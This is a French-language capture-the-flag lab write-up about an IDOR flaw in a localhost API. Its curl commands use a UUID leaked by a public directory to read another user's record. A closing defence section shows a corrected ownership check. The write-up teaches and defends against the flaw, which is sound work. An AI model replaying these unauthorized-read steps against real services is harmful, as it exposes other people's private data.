# Le Registre du Chancelier — IDOR (Difficile, UUID + JWT)

Challenge cible : **http://localhost:5013/**. Comptes de test : `Alice la Marchande /
alicepass123`, `Bob le Forgeron / bobpass123`. API JSON uniquement.

## Résumé

Ici, l'identifiant n'est **pas devinable** : c'est un UUID (ex: `386b4984-680d-449a-8981-...`),
impossible à énumérer par force brute. Mais un IDOR ne dépend jamais de la difficulté à deviner
l'identifiant — seulement de l'absence de vérification d'autorisation. Ce challenge montre le
scénario réaliste complet : (1) une fuite d'identifiant ailleurs dans l'application, (2) une route
de lecture qui vérifie l'authentification mais pas la propriété.

## Sous-types

### BOLA avec identifiant non énumérable
Contrairement à IDOR "facile" où l'id se devine, ici il faut d'abord **l'obtenir** via une autre
fonctionnalité qui le fuite — exactement comme dans un vrai audit : l'UUID voyage souvent plus
qu'on ne le pense (export, recherche, journal, email, requête voisine).

### Protection incohérente entre les routes (le vrai piège)
Le point le plus important de ce challenge : **la route d'écriture (PATCH) vérifie correctement la
propriété**, mais **la route de lecture (GET) l'a oubliée**. C'est l'un des schémas de bug les plus
fréquents en audit d'API réelles : l'équipe sécurise l'action "dangereuse" (modifier/supprimer) et
oublie que la lecture seule peut déjà tout exposer.

## 1. Se connecter et regarder son propre dossier

```bash
curl -s http://localhost:5013/api/login -H "Content-Type: application/json" \
  -d '{"nom":"Alice la Marchande","password":"alicepass123"}'
```

Récupère le `token` et l'`uuid` renvoyés, puis consulte ton propre dossier :

```bash
TOKEN="colle_le_token_ici"
MY_UUID="colle_ton_uuid_ici"
curl -s "http://localhost:5013/api/registre/$MY_UUID" -H "Authorization: Bearer $TOKEN"
```

Ça fonctionne normalement — rien d'anormal pour l'instant.

## 2. Chercher une fuite d'UUID ailleurs dans l'appli

L'application expose un "annuaire public" — pense à le tester, **sans même être connecté** :

```bash
curl -s "http://localhost:5013/api/annuaire?nom=chancelier"
```

Cette route ne devrait renvoyer qu'un nom et un rôle (c'est un annuaire public, après tout) — mais
elle renvoie aussi l'`uuid` interne du Chancelier. Fuite n°1 : un identifiant interne exposé par
une fonctionnalité qui n'avait aucune raison de le faire.

## 3. Exploiter l'IDOR sur la route de lecture

Avec TON token (celui d'Alice, un simple citoyen) et l'UUID du Chancelier récupéré à l'étape 2 :

```bash
curl -s "http://localhost:5013/api/registre/<uuid_du_chancelier>" \
  -H "Authorization: Bearer $TOKEN"
```

La route vérifie que le jeton est valide, mais jamais que `uuid_du_chancelier` appartient bien au
porteur du jeton. Le dossier complet du Chancelier sort, flag inclus dans `notes_privees`.

## 4. Vérifier que l'écriture, elle, est bien protégée

```bash
curl -s -X PATCH "http://localhost:5013/api/registre/<uuid_du_chancelier>" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"notes_privees":"test"}'
# -> 403 : cette route-là vérifie correctement la propriété
```

Note la différence : **403** ici (autorisation refusée) contre **200** sur la lecture au-dessus —
la même application, deux routes qui touchent la même ressource, deux niveaux de protection
différents. C'est exactement le genre d'incohérence qu'un audit méthodique (tester CHAQUE méthode
HTTP sur CHAQUE route, pas seulement celles qui semblent "sensibles") permet de détecter.

## 5. Où chercher ce genre de fuite d'identifiant en vrai

- Une recherche/annuaire qui renvoie plus de champs que nécessaire (over-fetching d'API).
- Des identifiants réutilisés entre plusieurs endpoints (le même UUID apparaît dans un export CSV,
  une URL de notification, un en-tête de réponse de débogage...).
- Des messages d'erreur qui révèlent l'id d'un objet voisin ("l'id 42 existe mais 41 n'existe pas"
  implique l'existence d'une séquence ou d'un schéma).
- Le DOM d'une page HTML qui embarque des id "cachés" dans des attributs `data-*` ou du JSON inline.

## Défense

- Chaque route qui accède à un objet doit répéter la vérification de propriété — **y compris, et
  surtout, les routes de lecture seule**, qui semblent "sans danger" mais exposent les données :

```python
@app.route("/api/registre/<cid>")
def get_registre(cid):
    citizen = current_citizen()
    if not citizen:
        return jsonify({"error": "jeton manquant ou invalide"}), 401
    target = CITIZENS.get(cid)
    if not target:
        return jsonify({"error": "dossier introuvable"}), 404
    if citizen["uuid"] != target["uuid"] and citizen["role"] != "chancelier":
        return jsonify({"error": "accès refusé"}), 403
    return jsonify({...})
```

- Centraliser cette vérification dans une fonction ou un décorateur partagé par TOUTES les routes
  qui touchent un objet (GET, PATCH, DELETE...), pour qu'une nouvelle route en hérite
  automatiquement au lieu de devoir y penser à chaque fois.
- Auditer systématiquement chaque endpoint avec chaque méthode HTTP, pas seulement celles qui
  "semblent" dangereuses — l'outil "Autorize" de Burp (déjà mentionné dans `courses/06-idor.md`)
  fait justement cette vérification automatiquement, méthode par méthode.
- Ne jamais renvoyer un identifiant interne (UUID, clé primaire) dans une réponse publique sans
  avoir vérifié qu'aucune donnée sensible n'y est indirectement reliée.
